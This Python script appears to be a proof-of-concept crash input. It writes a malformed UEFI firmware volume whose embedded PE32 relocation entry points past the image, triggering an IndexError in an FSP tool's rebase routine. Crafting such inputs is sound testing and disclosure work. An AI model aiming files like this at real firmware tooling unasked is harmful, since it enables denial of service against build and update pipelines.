import os
import struct

# Create a malformed FSP binary that triggers an IndexError in PeTeImage.Rebase
# Relocation offset points outside the image data

def create_malformed_rebase(filename):
    # EFI_FIRMWARE_VOLUME_HEADER
    fv_header = bytearray(b'\x00' * 16) # ZeroVector
    fv_header += b'\x00' * 16 # FileSystemGuid
    fv_header += struct.pack('<Q', 0x1000) # FvLength
    fv_header += b'_FVH' # Signature
    fv_header += struct.pack('<I', 0) # Attributes
    fv_header += struct.pack('<H', 0x48) # HeaderLength
    fv_header += struct.pack('<H', 0) # Checksum
    fv_header += struct.pack('<H', 0) # ExtHeaderOffset
    fv_header += b'\x00' # Reserved
    fv_header += b'\x02' # Revision
    fv_header += b'\x00' * (0x48 - len(fv_header))

    # FFS File Header at offset 0x48
    ffs_header = b'\x00' * 16 # Name
    ffs_header += b'\x00' # IntegrityCheck.Header
    ffs_header += b'\x00' # IntegrityCheck.File
    ffs_header += b'\x19' # Type (EFI_FV_FILETYPE.RAW)
    ffs_header += b'\x00' # Attributes
    ffs_header += struct.pack('<I', 0x100)[0:3] # Size (24-bit)
    ffs_header += b'\x00' # State

    # RAW Section at offset 0x48 + 0x18 = 0x60
    section_header = struct.pack('<I', 0xE0)[0:3] # Size (24-bit)
    section_header += b'\x10' # Type (EFI_SECTION_TYPE.PE32)

    # PE32 Header at offset 0x60 + 0x04 = 0x64
    pe_data = b'MZ' + b'\x00' * 58 + struct.pack('<H', 0x40) # DOS Header, e_lfanew = 0x40
    pe_data += b'PE\x00\x00' # NT Signature
    pe_data += struct.pack('<H', 0x14C) # Machine (i386)
    pe_data += struct.pack('<H', 0) # NumberOfSections
    pe_data += b'\x00' * 12 # TimeDateStamp, etc.
    pe_data += struct.pack('<H', 0xE0) # SizeOfOptionalHeader
    pe_data += struct.pack('<H', 0) # Characteristics

    # Optional Header
    pe_data += struct.pack('<H', 0x10B) # Magic (PE32)
    pe_data += b'\x00' * 26 # MajorLinkerVersion, ..., BaseOfData
    pe_data += struct.pack('<I', 0x1000) # ImageBase
    pe_data += b'\x00' * 40 # SectionAlignment, ..., NumberOfRvaAndSizes (we need at least 6)
    pe_data += struct.pack('<I', 16) # NumberOfRvaAndSizes

    # Data Directories
    pe_data += b'\x00' * (8 * 5) # Export, Import, Resource, Exception, Security

    # Base Relocation Directory at offset 0x64 + 0x40 + 0x18 + 0x60 = 0x11C
    reloc_rva = 0x200
    reloc_size = 0x0C
    pe_data += struct.pack('<I', reloc_rva)
    pe_data += struct.pack('<I', reloc_size)
    pe_data += b'\x00' * (8 * 10) # Remaining directories

    # Padding to reloc_rva
    pe_data += b'\x00' * (reloc_rva - len(pe_data))

    # PE_RELOC_BLOCK_HEADER
    pe_data += struct.pack('<I', 0x1000) # PageRVA
    pe_data += struct.pack('<I', 0x0C) # BlockSize

    # Relocation Entry: Type 3 (HIGHLOW), Offset 0xFFF
    # Target address = PageRVA + Offset = 0x1000 + 0xFFF = 0x1FFF
    # This is well beyond the PE image size (which is small here)
    pe_data += struct.pack('<H', (3 << 12) | 0xFFF)
    pe_data += struct.pack('<H', 0) # Padding

    fv_data = fv_header + ffs_header + section_header + pe_data
    fv_data += b'\x00' * (0x2000 - len(fv_data))

    with open(filename, 'wb') as f:
        f.write(fv_data)

if __name__ == '__main__':
    create_malformed_rebase('dos_rebase.fd')
    print("Created dos_rebase.fd")
